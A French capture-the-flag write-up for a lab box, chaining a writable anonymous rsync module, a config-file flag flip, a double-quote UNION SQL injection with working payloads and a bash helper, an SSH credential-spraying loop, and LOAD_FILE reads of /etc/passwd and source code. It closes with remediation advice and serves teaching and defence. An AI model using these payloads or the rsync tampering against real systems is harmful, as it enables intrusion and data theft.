# Too Far Gone

- **Catégorie :** injection
- **Difficulté :** insane (2500 pts)
- **Cible :** `10.10.0.31` (hostname interne : `alexandria`)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Scan nmap → port 873 (rsync) exposé + Apache + SSH
  └─> Module rsync anonyme "Conf" en R/W → mappé côté serveur vers /var/confs/
        └─> Dump de hospital.conf → clé "door = closed" qu'on contrôle
              └─> Push door = opened via rsync → /door/ dévoile un form POST vers config.php
                    └─> Champ "username" injecté dans SELECT * FROM users WHERE uname="$x"
                          └─> SQLi UNION-based (double-quote delimiter) : dump db.users (5 rows, dead end SSH)
                                └─> Escalade via LOAD_FILE() (privilège MySQL FILE sur dev@localhost)
                                      └─> Lecture directe de /home/rick/user.txt
                                            └─> Flag  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Abus d'un module rsync anonyme en écriture (upload arbitraire dans un dossier lu live par une webapp)
- Manipulation d'un fichier de configuration INI consommé par `parse_ini_file()` pour débloquer un endpoint caché
- Fingerprinting du délimiteur SQL par observation de codes HTTP 500 sur caractères spéciaux (`"` vs `'` vs `\`)
- SQL injection UNION-based via delimiter **double-quote**
- Détermination du nombre de colonnes via `ORDER BY`
- Énumération d'`information_schema` (schemas, tables, colonnes, variables)
- Lecture arbitraire de fichiers via `LOAD_FILE()` — sortie encodée en `HEX()` côté SQL puis décodée côté client (`xxd -r -p`) pour éviter la troncature multi-lignes / caractères de contrôle dans l'HTML
- Lecture du code source PHP pour confirmer la surface d'attaque

## Outils utilisés

`nmap`, `rsync`, `curl`, `bash`, `xxd` (hex decode)

---

## 1. Reconnaissance — scan Nmap

```bash
nmap -Pn -sV -p 21,22,80,443,873,3306,8080 10.10.0.31
```

```
PORT     STATE  SERVICE  VERSION
21/tcp   closed ftp
22/tcp   open   ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open   http     Apache httpd 2.4.68 ((Debian))
443/tcp  closed https
873/tcp  open   rsync    (protocol version 32)
3306/tcp closed mysql
8080/tcp closed http-proxy
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Analyse :** trois services vivants — SSH (cible probable d'un mouvement latéral), Apache (surface web), et **rsync sur 873**. Le port rsync exposé sur l'extérieur est un signal fort : dans 90 % des CTF où il apparaît, il y a un module anonyme mal configuré. MySQL fermé sur `3306` ne veut pas dire pas de DB — elle sera locale au serveur.

---

## 2. Reconnaissance web — la porte fermée

### 2.1 Page d'accueil `/door/`

```bash
curl -si http://10.10.0.31/door/
```

```
HTTP/1.1 200 OK
Content-Length: 356

<html><head><style>body{background-image: url(closed.jpg);background-size: cover;...}</style></head>
<h1>403 Forbidden</h1><!-- Make sure the door stay closed ! --></html>
```

**Analyse :** le "403 Forbidden" est **cosmétique** — le vrai code HTTP est 200. Le fond `closed.jpg` et surtout le commentaire HTML `<!-- Make sure the door stay closed ! -->` sont des indices narratifs très clairs : *quelque chose contrôle si la porte est ouverte ou fermée, et quelqu'un veut qu'elle reste fermée*.

### 2.2 Fuzzing des endpoints

```bash
ffuf -u http://10.10.0.31/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403
```

Découvertes :
- `/door/` (le fake 403)
- `/javascript/` (403 vide)
- `/server-status` (403 vide, mod_status)

```bash
ffuf -u http://10.10.0.31/door/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302
```

Découvertes :
- `/door/index.php` (356 bytes, le fake 403 par défaut)
- `/door/config.php` (200, **Content-Length: 0** — endpoint muet, mais existant !)
- `/door/closed.jpg` (image de fond)

**Analyse :** `config.php` retourne 200 vide sans paramètre — c'est un endpoint fonctionnel dont on ne voit pas la sortie. Suivant l'indice `door=closed`, il faut d'abord "ouvrir la porte" pour que `config.php` produise quelque chose.

> Leçon : un `Content-Length: 0` sur un `.php` est presque toujours un endpoint conditionnel, pas un fichier vide. Il attend qu'une condition externe soit vraie pour émettre.

---

## 3. Le module rsync anonyme

### 3.1 Découverte du module

```bash
rsync 10.10.0.31::
```

```
Conf            All Confs
```

**Un seul module, en accès anonyme.** Test de listing :

```bash
rsync 10.10.0.31::Conf/
```

```
drwxrwxr-x          4,096 2026/07/23 15:42:52 .
-rw-r--r--          4,620 2026/07/23 15:42:52 access.conf
-rw-r--r--          1,341 2026/07/23 15:42:52 bluezone.ini
-rw-r--r--          2,969 2026/07/23 15:42:52 debconf.conf
-rw-r--r--            112 2026/07/23 15:42:52 hospital.conf
-rw-r--r--            332 2026/07/23 15:42:52 ldap.conf
-rw-r--r--         94,404 2026/07/23 15:42:52 lvm.conf
-rw-r--r--          9,005 2026/07/23 15:42:52 mysql.ini
-rw-r--r--         70,207 2026/07/23 15:42:52 php.ini
-rw-r--r--            320 2026/07/23 15:42:52 ports.conf
-rw-r--r--            589 2026/07/23 15:42:52 resolv.conf
-rw-r--r--             29 2026/07/23 15:42:52 screen-cleanup.conf
-rw-r--r--          9,542 2026/07/23 15:42:52 smb.conf
```

**Analyse :** un dossier `d rwxrwxr-x` — écriture ouverte au groupe (et donc à l'utilisateur `nobody` du daemon rsync anonyme). Le nom `hospital.conf` (112 bytes) sort du lot au milieu de fichiers système standards — c'est très probablement le contrôleur de l'application. Le lot inclut aussi `bluezone.ini` (Seagull mainframe emulator, probablement une fausse piste) et `screen-cleanup.conf` (tmpfiles.d, sans intérêt).

### 3.2 Test d'écriture

```bash
echo "test" > /tmp/marker
rsync -v /tmp/marker 10.10.0.31::Conf/marker.txt
```

```
sending incremental file list
marker
sent 92 bytes  received 43 bytes  270.00 bytes/sec
```

Confirmation : **anonymous rsync R/W**. On peut modifier n'importe quel fichier du module.

---

## 4. `hospital.conf` — ouvrir la porte

### 4.1 Dump du fichier

```bash
rsync -q 10.10.0.31::Conf/hospital.conf /tmp/hospital.conf
cat /tmp/hospital.conf
```

```ini
[Web_App]
door = closed
user = rick
password = "EWRL0NFc6hbvbeiW&!ReFsENIygB5GvmVUDf5Srb"

[Details]
Local = No
```

**Analyse :** le format INI + la clé `door = closed` correspondent parfaitement au comportement observé sur `/door/`. On tient probablement le levier.

### 4.2 Modification et push

```bash
cat > /tmp/hp.conf <<'EOF'
[Web_App]
door = opened
user = rick
password = "EWRL0NFc6hbvbeiW&!ReFsENIygB5GvmVUDf5Srb"

[Details]
Local = No
EOF
rsync -q /tmp/hp.conf 10.10.0.31::Conf/hospital.conf
curl -s http://10.10.0.31/door/
```

```html
<html><head><style>body{background-image: url(opened.jpg);...}</style></head>
<div style='text-align:center'>
  <h1 style='text-align:center'>Find some survivors</h1>
  <form action='config.php' method='POST'>
    Name: <input type='text' name='username'/>
    <input value='search' type='submit'/>
  </form>
</div></html>
```

🎉 **La porte est ouverte.** Le webapp lit `hospital.conf` en live via `parse_ini_file()` (qu'on confirmera au §8 en lisant le code source), et un formulaire caché "Find some survivors" apparaît, pointant en POST vers `config.php`.

> Leçon : quand un serveur expose rsync en écriture anonyme, il ne suffit pas de lire — il faut *modifier* les fichiers pour observer l'impact runtime sur l'application qui les consomme.

---

## 5. Découverte d'une SQL injection

### 5.1 Comportement discriminant sur username

Le form envoie `username=X` en POST vers `config.php`. Test avec un survivant connu (Rick, le protagoniste de The Walking Dead) :

```bash
curl -si -X POST http://10.10.0.31/door/config.php --data-urlencode 'username=rick'
```

```
HTTP/1.1 200 OK
Content-Length: 560

<html>...<h1>Find some survivors</h1>...
<div>Username Old password<br>rick    carl<br /></div>
</body></html>
```

**Réponse : `rick / carl`** — le fils de Rick dans la série. Preuve qu'une DB indexe les survivants, avec un ancien mot de passe.

Baseline : un username inexistant renvoie **520 bytes**, avec un `<div></div>` vide.

```bash
for u in rick admin daryl carl michonne negan; do
  R=$(curl -s -o /dev/null -w "%{http_code}|%{size_download}" -X POST \
      "http://10.10.0.31/door/config.php" --data-urlencode "username=$u")
  echo "[$R] $u"
done
```

```
[200|560] rick
[200|520] admin
[200|520] daryl
[200|560] carl
[200|520] michonne
[200|520] negan
```

**Analyse :** les utilisateurs existants renvoient 560 bytes, les inexistants 520. On a un oracle parfait sur l'existence — la SQLi est probablement là.

### 5.2 Fingerprint du délimiteur

```bash
for p in "'" '"' '\\' ';' '`' '(' ')'; do
  R=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
      "http://10.10.0.31/door/config.php" --data-urlencode "username=$p")
  echo "[$R] $p"
done
```

```
[200] '
[500] "
[500] \
[200] ;
[200] `
[200] (
[200] )
```

**Analyse cruciale :** seuls `"` et `\` cassent la query (500). Le simple quote passe tranquillement. La query utilise donc **des doubles quotes comme délimiteur** — c'est le point crucial : la plupart des scripts SQLi automatiques (sqlmap default) testent surtout `'`, et auraient raté la vulnérabilité.

**Technique :** SQL injection basée sur `"` — le payload doit fermer la double quote pour injecter.

> Leçon : quand un caractère fait passer de 200 à 500 mais un autre non, c'est un fingerprint gratuit du délimiteur. `\` casse aussi parce qu'il échappe la double quote fermante, laissant une query non close.

---

## 6. Exploitation UNION-based

### 6.1 Nombre de colonnes

```bash
for n in 1 2 3 4 5; do
  R=$(curl -s -o /dev/null -w "%{http_code}|%{size_download}" -X POST \
      "http://10.10.0.31/door/config.php" \
      --data-urlencode "username=rick\" ORDER BY $n-- -")
  echo "[$R] ORDER BY $n"
done
```

```
[200|560] ORDER BY 1
[200|560] ORDER BY 2
[200|560] ORDER BY 3
[500|495] ORDER BY 4
[500|495] ORDER BY 5
```

**3 colonnes** dans la query originale.

### 6.2 Dump complet de la table

```bash
curl -s -X POST http://10.10.0.31/door/config.php \
     --data-urlencode 'username=rick" OR "1"="1'
```

```html
<div>
Username Old password<br>rick    carl<br />
Username Old password<br>carl    mycowboyhat<br />
Username Old password<br>glenn   sound_headed<br />
Username Old password<br>lori    mother_of_two<br />
Username Old password<br>negan   the_good_guy<br />
</div>
```

**5 utilisateurs dumpés :**

| Username | Old password    |
|----------|-----------------|
| rick     | carl            |
| carl     | mycowboyhat     |
| glenn    | sound_headed    |
| lori     | mother_of_two   |
| negan    | the_good_guy    |

### 6.3 Test SSH avec ces creds

```bash
for cred in rick:carl carl:mycowboyhat glenn:sound_headed lori:mother_of_two negan:the_good_guy; do
  U=${cred%:*}; P=${cred#*:}
  sshpass -p "$P" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 "$U@10.10.0.31" id 2>&1 | head -1
done
```

```
Permission denied, please try again.
Permission denied, please try again.
Permission denied, please try again.
Permission denied, please try again.
Permission denied, please try again.
```

**Aucun ne fonctionne.** Le label `Old password` était honnête — ce sont bien d'anciens mots de passe, obsolètes pour SSH. Il faut escalader la SQLi au-delà de la table `users`.

---

## 7. Énumération avec `information_schema` — helper HEX

Le grep sur `<br>` tronquait à la première ligne pour les payloads multi-lignes (LOAD_FILE) et cassait sur les caractères non-alphanumériques. Solution : envelopper la value dans `HEX()` côté SQL, décoder côté client avec `xxd -r -p`.

```bash
sqli_hex() {
  local Q="$1"
  curl -s -X POST http://10.10.0.31/door/config.php \
       --data-urlencode "username=zzz\" UNION SELECT 1,HEX(($Q)),3-- -" \
    | grep -oE 'Old password<br>[0-9A-F]+' | head -1 \
    | sed 's/Old password<br>//' | xxd -r -p
  echo
}
```

### 7.1 Variables système

```bash
sqli_hex "SELECT CONCAT_WS('|', @@datadir, @@basedir, @@version_compile_os, USER(), @@hostname)"
```

```
/var/lib/mysql/|/usr|debian-linux-gnu|dev@localhost|alexandria
```

**Analyse :**
- Utilisateur MySQL : `dev@localhost`
- Hostname : **`alexandria`** — la ville-refuge des saisons 5–11 de The Walking Dead. Confirmation absolue du thème.

### 7.2 Databases et tables

```bash
sqli_hex "SELECT GROUP_CONCAT(schema_name SEPARATOR '|') FROM information_schema.schemata"
# → information_schema|db

sqli_hex "SELECT GROUP_CONCAT(table_schema,'.',table_name SEPARATOR '|') FROM information_schema.tables WHERE table_schema='db'"
# → db.users

sqli_hex "SELECT GROUP_CONCAT(column_name SEPARATOR '|') FROM information_schema.columns WHERE table_name='users' AND table_schema='db'"
# → id|uname|password
```

**Analyse :** une seule DB applicative (`db`), une seule table (`users`), trois colonnes (`id, uname, password`). Aucun trésor caché dans la DB — le vecteur suivant doit être le **filesystem**.

---

## 8. Lecture arbitraire — `LOAD_FILE()`

### 8.1 Confirmation du privilège FILE

```bash
sqli_hex "SELECT LOAD_FILE('/etc/passwd')"
```

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
[...]
mysql:x:100:101:MariaDB Server:/nonexistent:/bin/false
sshd:x:995:65534:sshd user:/run/sshd:/usr/sbin/nologin
rick:x:1000:1000::/home/rick:/bin/bash
```

**`LOAD_FILE()` fonctionne** → le user MySQL `dev@localhost` a le privilège `FILE`. Un seul humain dans `/etc/passwd` : **rick**, avec `/home/rick`. Le `user.txt` est presque certainement là.

### 8.2 Lecture du code source `config.php`

Pour confirmer la structure avant de tirer le flag :

```bash
sqli_hex "SELECT LOAD_FILE('/var/www/html/door/config.php')"
```

```php
<?php
$ini = parse_ini_file('/var/confs/hospital.conf');
if($ini['door']=='opened'){
  echo "<html>...<form action='config.php' method='POST'>...</form>...";

  $query=$_POST["username"];
  $mysqli = new mysqli("localhost","dev","password","db");
  if ($mysqli -> connect_errno) {
    echo "Failed to connect to MySQL: " . $mysqli -> connect_error;
    exit();
  }
  if ($result = $mysqli -> query('SELECT * FROM users where uname="'.$query.'"')) {
    echo '<div>';
    while ($row = $result->fetch_array()) {
      echo "Username\tOld password<br>";
      echo $row['uname'] . "\t" . $row['password'];
      echo "<br />";
    }
    echo '</div>';
    $result -> free_result();
  }
  echo '</body></html>';
}
else{
  echo "";
}
?>
```

**Analyse — tout est confirmé :**
- Le module rsync `Conf` correspond bien à `/var/confs/` (le mapping était invisible côté rsync)
- `parse_ini_file()` lit `hospital.conf` à chaque requête (pas de cache) — d'où l'effet live de nos modifications
- La query est bien `SELECT * FROM users WHERE uname="$query"` — concaténation directe, delimiter double-quote, aucun escape
- Credentials MySQL en clair : **`dev` / `password`** (superflu maintenant, mais parfait pour la remédiation)

---

## 9. Récupération du flag

Il n'y a qu'un seul home utilisateur (rick). Un `cat /home/rick/user.txt` via `LOAD_FILE` :

```bash
sqli_hex "SELECT LOAD_FILE('/home/rick/user.txt')"
```

```
EPI{********}
```

🏁 **Challenge validé.**

Le flag est un jeu de mots sur **"We are the walking dead"** — la réplique de Rick dans le season 5 finale ("*Try Something*", S5E10), qui donne aussi son titre à cette box (*Too Far Gone* est le mid-season finale de la saison 4, où Rick perd Alexandria… enfin, presque).

---

## Remédiations (bonnes pratiques défensives)

- **rsync anonyme en écriture** : `read only = no` sur un module public est une catastrophe. Toujours exiger une authentification (`auth users` + `secrets file` chmod 600), restreindre par IP (`hosts allow = 10.0.0.0/8`), et — même en lecture — ne jamais exposer un dossier contenant des fichiers de configuration lus par une application web. Sur ce challenge, une seule directive `read only = yes` aurait supprimé toute la chaîne.
- **Fichier INI de config lu en live depuis une source non-fiable** : `parse_ini_file('/var/confs/hospital.conf')` est ici un backdoor déguisé — l'attaquant contrôle le fichier via rsync, donc contrôle l'état de l'application. Les fichiers de config d'une webapp doivent vivre dans un chemin isolé (non partagé), lisible uniquement par le user Apache, et vérifiés par intégrité (checksum au boot, ou compilés dans l'image container en read-only).
- **SQL injection classique par concaténation** : `$mysqli->query('SELECT * FROM users where uname="'.$query.'"')` — pas d'échappement, delimiter fragile (double quote). Utiliser **exclusivement** des requêtes préparées (`prepare()` + `bind_param()`). Aucun filtre de contenu ne résout une SQLi introduite par concaténation.
- **Privilège `FILE` sur le user applicatif MySQL** : `dev@localhost` a `FILE` sans en avoir besoin, ce qui transforme une SQLi UNION en LFI complète (`LOAD_FILE`) et potentiellement en RCE (`INTO OUTFILE` dans le webroot). Le user MySQL applicatif ne doit avoir que `SELECT/INSERT/UPDATE/DELETE` sur ses tables applicatives (`REVOKE FILE ON *.* FROM 'dev'@'localhost';`).
- **Password MySQL en clair dans le code PHP (`dev:password`)** : lire depuis une variable d'environnement, ou mieux, depuis un secret manager. Dans tous les cas ne jamais commit des secrets dans un fichier PHP servi par le webroot.
- **Users applicatifs stockés en clair** : la colonne `password` contient du plaintext. Utiliser `password_hash()` (bcrypt/argon2id) au stockage et `password_verify()` à la vérification. Bonus : cela aurait empêché la fuite exploitable après le dump SQLi.
- **Message d'erreur `500` sur `"` ou `\`** : les erreurs SQL brutes filtrent trop d'info au client — un attaquant peut fingerprinter le delimiter en 30 secondes. Toujours `display_errors = Off` en prod, logger côté serveur uniquement, et servir une page générique via `ErrorDocument 500`.
- **Comportement discriminant sur username connu vs inconnu** (560 vs 520 bytes) : oracle offert à l'attaquant sur l'existence des utilisateurs. Renvoyer une réponse à taille constante (« aucun résultat » vs « résultats masqués ») et un délai constant supprime l'oracle.
- **"Security by narrative" (`door = closed`, `Make sure the door stay closed`)** : mettre une condition applicative derrière un fichier INI modifiable par un attaquant ne cache rien. Si l'endpoint `config.php` doit être désactivé, il faut le retirer du filesystem ou l'interdire au niveau du vhost (`Require all denied` sur `Location /door/config.php`).
